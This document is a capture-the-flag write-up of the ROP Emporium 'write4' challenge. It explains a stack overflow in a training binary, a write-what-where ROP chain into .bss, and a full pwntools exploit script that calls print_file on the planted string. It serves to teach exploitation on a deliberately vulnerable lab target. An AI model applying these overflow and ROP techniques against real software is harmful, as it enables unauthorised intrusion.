# ROP Emporium — `write4` x86_64 Writeup
## Overview

| Item | Detail |
|---|---|
| Binary | `write4` — x86-64, not stripped, no PIE |
| Library | `libwrite4.so` — contains `pwnme()` and `print_file()` |
| Goal | Overflow a stack buffer, **write the string `"flag.txt"` into memory
ourselves**, then call `print_file()` on it |

![checksec / binary info](.assets/01.png)

## The Bug

`pwnme()` (inside `libwrite4.so`) reads up to `0x200` bytes into a 32-byte
stack buffer with no bounds check — classic overflow.
with helper function `print_file` to print the flag

**Offset to the saved return address:**

```
32 bytes (buffer) + 8 bytes (saved RBP) = 40 bytes
```

## Why We Need to "Write" Something Ourselves

Unlike `callme`, this challenge's win function is `print_file(filename)` — it
takes a **pointer to a string** as its argument, not a fixed value like
`0xdeadbeef`. The problem: the string `"flag.txt"` doesn't already exist
anywhere in the binary's memory, so we have no address to point to.

We have to place that string into memory ourselves, at an address we control,
*before* calling `print_file()` on it.

## Where Do We Write It? — The BSS Segment

The **most common place** to stash a string like this is the **`.bss`
section**. `.bss` holds uninitialized global/static data, which means:

- It's a writable memory region. (most important)
- Its address is fixed and known in advance (no PIE on this binary).
- It's normally empty/zeroed at runtime, so we have free, predictable space
  to drop our own data into without corrupting anything the program needs.

That's exactly why we go looking for a **"write what-where" gadget** — a
gadget that can move a fully-controlled value into a fully-controlled memory
address — so we can copy `"flag.txt"` byte-by-byte (well, 8 bytes at a time)
into `.bss`, then hand that address to `print_file()`.

![bss address in readelf](.assets/02.png)

## The Gadgets

```
0x400690: pop r14 ; pop r15 ; ret
0x400628: mov qword ptr [r14], r15 ; ret
0x400693: pop rdi ; ret
```

- `pop r14 ; pop r15 ; ret` loads a **destination address** into `r14` and
  the **8 bytes to write** into `r15`.
- `mov [r14], r15 ; ret` performs the actual write — this is our
  "write4" primitive.
- `pop rdi ; ret` then loads the `.bss` address into `rdi` to pass it as
  `print_file()`'s argument.

![gadget list](.assets/03.png)

## Chain Layout

```
[ 40 bytes padding                         ]
[ pop r14 ; pop r15 ; ret                  ]
[ bss address ][ "flag.txt\0" (8 bytes)    ]
[ mov [r14], r15 ; ret                     ]   ; writes "flag.txt" into .bss
[ pop rdi ; ret                            ]
[ bss address                              ]
[ print_file@plt                           ]
```

## Exploit Script (`solve.py`)

```python
from pwn import *

binary = './write4'
elf = context.binary = ELF(binary)

flag = b"flag.txt"
bss = 0x601038 + 8   # a safe spot inside .bss

POP     = 0x400690   # pop r14 ; pop r15 ; ret
MOV     = 0x400628   # mov qword ptr [r14], r15 ; ret
POP_RDI = 0x400693   # pop rdi ; ret
RET     = 0x4004e6   # ret (stack alignment)

payload = flat(
    b"A" * 40,
    RET,
    POP, bss, flag,
    MOV,
    POP_RDI, bss,
    elf.plt['print_file']
)

p = process()
p.recvuntil(b">")
p.sendline(payload)
p.interactive()
```

## Result

Running the exploit writes `"flag.txt"` into `.bss`, points `print_file()` at
it, and the flag is printed to the screen.

![successful exploit run / flag](.assets/05.png)